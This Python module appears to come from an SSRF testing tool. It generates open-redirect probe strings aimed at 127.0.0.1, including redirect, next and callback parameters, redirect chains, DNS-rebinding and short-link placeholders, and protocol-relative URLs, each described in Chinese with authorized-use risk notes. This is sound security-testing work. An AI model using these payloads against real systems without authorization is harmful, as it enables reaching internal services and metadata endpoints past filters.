"""Category E: redirect and jump-oriented probes (string generation only)."""

from __future__ import annotations

from urllib.parse import quote

from ..url_utils import parse_url, to_protocol_relative
from .base import Transform


def _embedded_url(text: str) -> str | None:
    """Find the first absolute URL inside a parameter fragment."""

    import re

    match = re.search(r"[A-Za-z][A-Za-z0-9+.\-]*://[^\s&\"']+", text)
    return match.group(0) if match else None


def _append_redirect_param(target: str, name: str, first_value: str | None = None) -> str:
    if target.startswith("?"):
        value = first_value or _embedded_url(target) or target
        return f"{target}&{name}={value}"
    if target.startswith("&"):
        value = first_value or _embedded_url(target) or target
        return f"{target}&{name}={value}"
    return f"?{name}={first_value if first_value is not None else target}"


class Redirect302Param(Transform):
    id = "redirect_302_param"
    name = "302 跳转参数"
    category = "redirect"
    description = "生成 ?redirect=<目标> 形式的跳转参数，假设开放重定向端点会以 302 跳转到该目标。"
    applicable_when = [
        "redirect_followed",
        "domain_whitelist",
        "metadata_blocked",
        "scheme_whitelist_http",
    ]
    output_protocols = ["preserve"]
    risk_note = "仅当目标端点存在开放重定向且服务端会跟随跳转时才有意义；本工具不请求该 URL。"
    blocked_by = ["redirect_not_followed", "question_filtered", "json_body_only", "form_body_only"]
    example = "?redirect=http://127.0.0.1/"

    def apply(self, target: str) -> str:
        return _append_redirect_param(target, "redirect")


class RedirectChain(Transform):
    id = "redirect_chain"
    name = "多级跳转链参数"
    category = "redirect"
    description = "同时生成 next 与 redirect 两个跳转参数，用于验证多级跳转校验不一致。"
    applicable_when = ["redirect_followed", "domain_whitelist", "scheme_whitelist_http", "regex_waf"]
    output_protocols = ["preserve"]
    risk_note = "跳转链每一层都可能被单独校验；实际是否存在跳转与跟随行为需在授权环境中手工确认。"
    blocked_by = ["redirect_not_followed", "question_filtered", "json_body_only", "form_body_only"]
    example = "?next=http://127.0.0.1/&redirect=http://127.0.0.1/"

    def apply(self, target: str) -> str:
        if target.startswith(("?", "&")):
            embedded = _embedded_url(target) or target
            return _append_redirect_param(_append_redirect_param(target, "next", embedded), "redirect", embedded)
        return f"?next={target}&redirect={target}"


class OpenRedirectParam(Transform):
    id = "open_redirect_param"
    name = "开放重定向参数"
    category = "redirect"
    description = "生成最常见的 ?next=<目标> 参数，用于开放重定向端点。"
    applicable_when = ["redirect_followed", "domain_whitelist", "scheme_whitelist_http"]
    output_protocols = ["preserve"]
    risk_note = "依赖于应用是否读取 next 参数并跳转；只生成参数片段，不验证端点。"
    blocked_by = ["redirect_not_followed", "question_filtered", "json_body_only", "form_body_only"]
    example = "?next=http://127.0.0.1/"

    def apply(self, target: str) -> str:
        return _append_redirect_param(target, "next")


class RedirectCallbackParam(Transform):
    id = "redirect_callback_param"
    name = "callback 跳转参数"
    category = "redirect"
    description = "生成 ?callback=<目标> 参数，适配回调地址式的跳转或抓取字段。"
    applicable_when = ["redirect_followed", "domain_whitelist"]
    output_protocols = ["preserve"]
    risk_note = "callback 也可能被应用当成 JSONP 函数名或 webhook 地址，具体含义取决于端点实现。"
    blocked_by = ["redirect_not_followed", "question_filtered", "json_body_only", "form_body_only"]
    example = "?callback=http://127.0.0.1/"

    def apply(self, target: str) -> str:
        return _append_redirect_param(target, "callback")


class LocationHeaderHint(Transform):
    id = "location_header_hint"
    name = "Location 响应头提示"
    category = "redirect"
    description = "生成 Location: <目标> 的文本提示，供手工构造 302 响应时参考。"
    applicable_when = ["header_not_checked"]
    output_protocols = ["preserve"]
    hint_only = True
    risk_note = "这是知识提示而非 URL；是否跳转取决于服务端实现，工具不会构造响应或发起请求。"
    blocked_by = ["json_body_only", "form_body_only"]
    example = "Location: http://127.0.0.1/"

    def apply(self, target: str) -> str:
        return f"Location: {target}"


class DNSRebindingHint(Transform):
    id = "dns_rebinding_hint"
    name = "DNS Rebinding 跳转占位"
    category = "redirect"
    description = "生成 ?next=http://{rebind-domain}/ 的重定向占位，表示由攻击者控制的域名先解析到公网、再解析到内网。"
    applicable_when = ["dns_rebind_possible", "domain_whitelist", "metadata_blocked", "redirect_followed"]
    output_protocols = ["preserve"]
    hint_only = True
    risk_note = "占位符不是真实域名；不做 DNS 解析。需要自行准备 TTL 极短的域名与第二次解析行为，且仅在授权范围内使用。"
    blocked_by = ["dns_rebind_blocked", "redirect_not_followed", "question_filtered", "json_body_only", "form_body_only"]
    example = "?next=http://{rebind-domain}/"

    def apply(self, target: str) -> str:
        parsed = parse_url(target)
        path = parsed.path if parsed.has_authority and parsed.path.startswith("/") else "/"
        return f"?next=http://{{rebind-domain}}{path}"


class ShortLinkPlaceholder(Transform):
    id = "short_link_placeholder"
    name = "短链跳转占位"
    category = "redirect"
    description = "生成使用 {short-link} 占位符的短链形式，编码后的目标放在 to 参数中。"
    applicable_when = ["redirect_followed", "domain_whitelist"]
    output_protocols = ["https"]
    hint_only = True
    risk_note = "不创建真实短链、不请求短链服务；{short-link} 需替换为授权测试中可用的占位或自建跳转。"
    blocked_by = ["redirect_not_followed", "question_filtered", "json_body_only", "form_body_only"]
    example = "https://{short-link}/?to=http%3A%2F%2F127.0.0.1%2F"

    def apply(self, target: str) -> str:
        return f"https://{{short-link}}/?to={quote(target, safe='')}"


class RedirectProtocolRelative(Transform):
    id = "redirect_protocol_relative"
    name = "协议相对跳转参数"
    category = "redirect"
    description = "生成 ?next=//host/path 的协议相对跳转参数，使目标继承当前页面协议。"
    applicable_when = ["redirect_followed", "scheme_whitelist_http", "metadata_blocked"]
    output_protocols = ["relative"]
    risk_note = "只有当跳转端点接受协议相对 URL 且服务端会跟随跳转时才有意义。"
    blocked_by = ["redirect_not_followed", "question_filtered", "json_body_only", "form_body_only"]
    example = "?next=//127.0.0.1/"

    def apply(self, target: str) -> str:
        relative = to_protocol_relative(target)
        return f"?next={relative}"


TRANSFORMS = [
    Redirect302Param,
    RedirectChain,
    OpenRedirectParam,
    RedirectCallbackParam,
    LocationHeaderHint,
    DNSRebindingHint,
    ShortLinkPlaceholder,
    RedirectProtocolRelative,
]
